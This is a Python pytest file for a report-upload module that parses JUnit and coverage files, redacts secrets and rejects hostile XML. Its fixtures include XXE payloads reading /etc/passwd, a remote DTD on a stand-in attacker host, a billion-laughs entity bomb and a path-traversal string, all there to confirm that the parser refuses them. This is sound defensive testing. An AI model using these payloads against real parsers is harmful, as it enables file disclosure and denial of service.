"""Uploaded test/coverage reports: hardened parsing, redaction, mapping, comparison. Nothing here runs the uploaded content."""
import json

import pytest

from siorf.platform_audit import result_reports as rr


def junit(*cases, root="testsuites"):
    body = "".join(cases)
    inner = f'<testsuite name="s">{body}</testsuite>'
    return (f"<testsuites>{inner}</testsuites>" if root == "testsuites" else inner).encode()


def case(name, status=None, message="", text="", classname="tests.test_a", time="0.5", extra=""):
    child = f'<{status} message="{message}">{text}</{status}>' if status else ""
    t = f' time="{time}"' if time is not None else ""
    return f'<testcase classname="{classname}" name="{name}"{t}>{child}{extra}</testcase>'


def parse(data):
    return rr.parse_junit([("junit.xml", data)])


# ---- JUnit -----------------------------------------------------------------
@pytest.mark.parametrize("root", ["testsuites", "testsuite"])
def test_junit_totals_come_from_test_cases(root):
    data = junit(case("a"), case("b", "failure", "boom", "trace"), case("c", "error", "bad"), case("d", "skipped"),
                 case("e", extra="<system-out>password=zzz</system-out>"), root=root)
    out = parse(data)
    assert out["totals"] == {"tests": 5, "passed": 2, "failed": 1, "errors": 1, "skipped": 1, "duration_seconds": 2.5}
    assert [(f["name"], f["status"]) for f in out["failures"]] == [("b", "failed"), ("c", "error")]
    assert out["failures"][0]["message"] == "boom\ntrace"
    assert "zzz" not in json.dumps(out)                    # system-out is never kept


def test_declared_summary_attributes_are_not_trusted():
    out = parse(b'<testsuite tests="900" failures="0"><testcase name="a"><failure message="x"/></testcase></testsuite>')
    assert out["totals"]["tests"] == 1 and out["totals"]["failed"] == 1


def test_missing_timings_are_unknown_not_zero_and_empty_report_is_flagged():
    assert parse(junit(case("a", time=None)))["totals"]["duration_seconds"] is None
    assert parse(junit(case("a", time="nan")))["totals"]["duration_seconds"] is None
    empty = parse(b"<testsuites/>")
    assert empty["totals"]["tests"] == 0 and any("no <testcase>" in w for w in empty["warnings"])


def test_repeated_test_keeps_worst_outcome_and_several_files_combine():
    out = rr.parse_junit([("a.xml", junit(case("a", "failure", "x"))), ("b.xml", junit(case("a"), case("b")))])
    assert out["totals"]["tests"] == 3 and len(out["outcomes"]) == 2
    assert sorted(out["outcomes"].values()) == ["f", "p"]
    assert any("repeat" in w for w in out["warnings"])


def test_failure_message_is_bounded_and_failure_list_is_capped(monkeypatch):
    out = parse(junit(case("a", "failure", "m", "x" * 100_000)))
    f = out["failures"][0]
    assert f["message_truncated"] is True and len(f["message"]) <= rr.MAX_MESSAGE + len("...[TRUNCATED]")
    monkeypatch.setattr(rr, "MAX_STORED_FAILURES", 2)
    out = parse(junit(*[case(f"t{i}", "failure", "m") for i in range(5)]))
    assert len(out["failures"]) == 2 and out["totals"]["failed"] == 5 and len(out["outcomes"]) == 5


@pytest.mark.parametrize("secret_text,secret", [
    ("password=hunter2hunter2", "hunter2hunter2"),
    ("DB_PASSWORD: s3cr3tvalue", "s3cr3tvalue"),
    ("{&quot;api_key&quot;: &quot;abcdef123456&quot;}", "abcdef123456"),
    ("Authorization: Bearer abcdefghijklmnop", "abcdefghijklmnop"),
    ("Authorization: Basic dXNlcjpwYXNzd29yZA==", "dXNlcjpwYXNzd29yZA"),
    ("connect postgresql://app:pg-pass-9@db:5432/x failed", "pg-pass-9"),
    ("key AKI\x41ABCDEFGHIJKLMNOP", "AKI\x41ABCDEFGHIJKLMNOP"),
    ("ghp_abcdefghijklmnopqrstuvwxyz0123", "ghp_abcdefghijklmnopqrstuvwxyz0123"),
    ("-----BEGIN RSA PRIVATE KEY-----\nMIIEowIBAAKCAQEA\n-----END RSA PRIVATE KEY-----", "MIIEowIBAAKCAQEA"),
    ("-----BEGIN PRIVATE KEY-----\nMIIEunterminated", "MIIEunterminated"),
])
def test_secrets_are_redacted_from_messages_and_names(secret_text, secret):
    data = junit(case(f"t[{secret_text}]", "failure", secret_text, secret_text))
    assert secret not in json.dumps(parse(data))


def test_secret_crossing_the_raw_cut_is_not_stored():
    token = "eyJ" + "a" * 20 + ".eyJ" + "b" * 20 + "." + "c" * 20
    for pad in range(rr._RAW_MESSAGE - 60, rr._RAW_MESSAGE, 7):
        text, truncated = rr.redact_text("x " * (pad // 2) + token, 10_000)
        assert truncated and "eyJaaaa" not in text


# ---- malicious XML ----------------------------------------------------------
BILLION = (b'<?xml version="1.0"?><!DOCTYPE l [<!ENTITY a "aaaaaaaaaa"><!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;">]>'
           b'<testsuite><testcase name="&b;"/></testsuite>')
XXE = (b'<?xml version="1.0"?><!DOCTYPE t [<!ENTITY x SYSTEM "file:///etc/passwd">]>'
       b'<testsuite><testcase name="a"><failure message="m">&x;</failure></testcase></testsuite>')
REMOTE_DTD = b'<?xml version="1.0"?><!DOCTYPE testsuite SYSTEM "http://attacker.invalid/x.dtd"><testsuite/>'
PARAM = b'<?xml version="1.0"?><!DOCTYPE t [<!ENTITY % p SYSTEM "file:///etc/passwd"> %p;]><testsuite/>'
BARE_DOCTYPE = b"<!DOCTYPE testsuite><testsuite/>"


@pytest.mark.parametrize("payload", [BILLION, XXE, REMOTE_DTD, PARAM, BARE_DOCTYPE, XXE.decode().encode("utf-16")],
                         ids=["billion-laughs", "xxe", "remote-dtd", "parameter-entity", "bare-doctype", "utf16-xxe"])
def test_any_doctype_is_rejected(payload):
    with pytest.raises(rr.ReportError, match="DOCTYPE"):
        parse(payload)
    with pytest.raises(rr.ReportError, match="DOCTYPE"):
        rr.parse_coverage([("c.xml", payload.replace(b"testsuite", b"coverage"))])


def test_undeclared_entity_broken_xml_and_wrong_root_are_rejected():
    for bad in (b"<testsuite><testcase name='&nope;'/></testsuite>", b"<testsuite><testcase>", b"\x00\x01garbage", b"<?xml version='1.0' encoding='no-such'?><testsuite/>"):
        with pytest.raises(rr.ReportError):
            parse(bad)
    with pytest.raises(rr.ReportError, match="not a JUnit"):
        parse(b"<html><body/></html>")


def test_element_depth_and_case_limits(monkeypatch):
    with pytest.raises(rr.ReportError, match="nested"):
        parse(b"<testsuites>" + b"<testsuite>" * 200 + b"</testsuite>" * 200 + b"</testsuites>")
    monkeypatch.setattr(rr, "MAX_XML_ELEMENTS", 10)
    with pytest.raises(rr.ReportError, match="XML elements") as exc:
        parse(junit(*[case(f"t{i}") for i in range(20)]))
    assert exc.value.status_code == 413
    monkeypatch.setattr(rr, "MAX_XML_ELEMENTS", 1000)
    monkeypatch.setattr(rr, "MAX_TEST_CASES", 3)
    with pytest.raises(rr.ReportError, match="test cases"):
        parse(junit(*[case(f"t{i}") for i in range(4)]))


# ---- coverage ----------------------------------------------------------------
COBERTURA = b"""<?xml version="1.0" ?>
<coverage line-rate="0.99"><sources><source>/app/siorf</source></sources><packages><package><classes>
<class filename="api/routers/a.py"><methods><method><lines><line number="1" hits="1"/></lines></method></methods>
<lines><line number="1" hits="1"/><line number="2" hits="0"/></lines></class>
</classes></package></packages></coverage>"""
COVJSON = json.dumps({"meta": {}, "files": {"siorf\\api\\routers\\b.py": {"executed_lines": [1, 2, 3], "missing_lines": [4]}}}).encode()
LCOV = b"TN:\nSF:C:\\work\\frontend\\lib\\x.ts\nDA:1,5\nDA:2,0\nLF:2\nLH:1\nend_of_record\nSF:lib/y.ts\nLF:10\nLH:4\nend_of_record\n"


def test_all_three_formats_merge_per_file():
    cov = rr.parse_coverage([("coverage.xml", COBERTURA), ("coverage.json", COVJSON), ("lcov.info", LCOV)])
    assert cov["formats"] == ["cobertura-xml", "coverage.py-json", "lcov"]
    rows = {r["path"]: (r["covered"], r["lines"]) for r in cov["files"]}
    assert rows == {"api/routers/a.py": (1, 2), "siorf/api/routers/b.py": (3, 4), "work/frontend/lib/x.ts": (1, 2), "lib/y.ts": (4, 10)}
    assert (cov["covered"], cov["lines"], cov["percent"]) == (9, 18, 50.0)


def test_same_file_in_two_reports_is_a_union_not_a_sum():
    other = b"SF:api/routers/a.py\nDA:2,1\nend_of_record\n"
    cov = rr.parse_coverage([("coverage.xml", COBERTURA), ("lcov.info", other)])
    assert [(r["covered"], r["lines"]) for r in cov["files"]] == [(2, 2)]


def test_nothing_measured_is_unknown():
    cov = rr.parse_coverage([("c.json", json.dumps({"files": {"a/b.py": {"executed_lines": [], "missing_lines": []}}}).encode())])
    assert cov["percent"] is None and rr.map_coverage(cov["files"], [])[0]["percent"] is None


@pytest.mark.parametrize("bad", [b"{not json", b'{"files": {}}', b'{"totals": 1}', b"[" * 100_000, b'{"a":' * 100_000,
                                 b"hello world", b"<testsuite/>", b'<coverage/>'],
                         ids=["broken-json", "empty-files", "no-files-key", "deep-array", "deep-object", "text", "junit-xml", "empty-cobertura"])
def test_unusable_coverage_is_rejected(bad):
    with pytest.raises(rr.ReportError):
        rr.parse_coverage([("c", bad)])


def test_coverage_limits(monkeypatch):
    monkeypatch.setattr(rr, "MAX_COVERED_FILES", 1)
    with pytest.raises(rr.ReportError, match="files"):
        rr.parse_coverage([("l", LCOV)])
    monkeypatch.setattr(rr, "MAX_COVERED_FILES", 100)
    monkeypatch.setattr(rr, "MAX_LINE_ENTRIES", 1)
    with pytest.raises(rr.ReportError, match="line entries"):
        rr.parse_coverage([("l", LCOV)])


# ---- mapping -------------------------------------------------------------------
def row(path, alternates=()):
    return {"path": path, "lines": 4, "covered": 2, "alternates": list(alternates)}


INVENTORY = ["siorf/api/routers/a.py", "siorf/api/routers/b.py", "svc1/app/main.py", "svc2/app/main.py", "setup.py", "frontend/lib/x.ts"]


@pytest.mark.parametrize("report,expected,match", [
    ("siorf/api/routers/a.py", "siorf/api/routers/a.py", "unambiguous"),      # exact
    ("api/routers/a.py", "siorf/api/routers/a.py", "unambiguous"),            # relative to a sub-directory
    ("app/siorf/api/routers/a.py", "siorf/api/routers/a.py", "unambiguous"),  # absolute inside a container
    ("app/main.py", None, "ambiguous"),
    ("a.py", None, "not_in_inventory"),                                       # a bare name matches nothing
    ("other/setup.py", None, "not_in_inventory"),                             # one-segment inventory path is no suffix match
    ("../../etc/passwd", None, "not_in_inventory"),
    ("setup.py", "setup.py", "unambiguous"),
])
def test_path_mapping_is_only_made_when_unambiguous(report, expected, match):
    m = rr.map_coverage([row(report)], INVENTORY)[0]
    assert (m["inventory_path"], m["match"]) == (expected, match)


def test_declared_source_root_resolves_and_double_claims_are_ambiguous():
    assert rr.map_coverage([row("main.py", ["work/svc1/app/main.py"])], INVENTORY)[0]["inventory_path"] == "svc1/app/main.py"
    both = rr.map_coverage([row("api/routers/a.py"), row("x/siorf/api/routers/a.py")], INVENTORY)
    assert [m["match"] for m in both] == ["ambiguous", "ambiguous"]
    routers = rr.router_coverage(both, ["siorf/api/routers/a.py", "siorf/api/routers/b.py"])
    assert [(r["state"], r["percent"]) for r in routers] == [("ambiguous", None), ("no_data", None)]


# ---- comparison ------------------------------------------------------------------
def test_comparison_never_calls_an_absent_test_fixed():
    old = parse(junit(case("fixme", "failure", "x"), case("breaks"), case("stays", "error", "x"), case("gone", "failure", "x"),
                      case("skipit", "failure", "x")))
    new = parse(junit(case("fixme"), case("breaks", "failure", "y"), case("stays", "failure", "y"), case("skipit", "skipped"),
                      case("brandnew", "failure", "z")))
    diff = rr.compare(new, old)
    names = {k: [t["name"] for t in v["tests"]] for k, v in diff.items() if isinstance(v, dict)}
    assert names == {"newly_failing": ["breaks"], "failing_not_in_previous": ["brandnew"], "fixed": ["fixme"], "still_failing": ["stays"],
                     "previously_failing_now_skipped": ["skipit"], "previously_failing_not_in_report": ["gone"]}
    assert (diff["tests_added"], diff["tests_removed"]) == (1, 1)
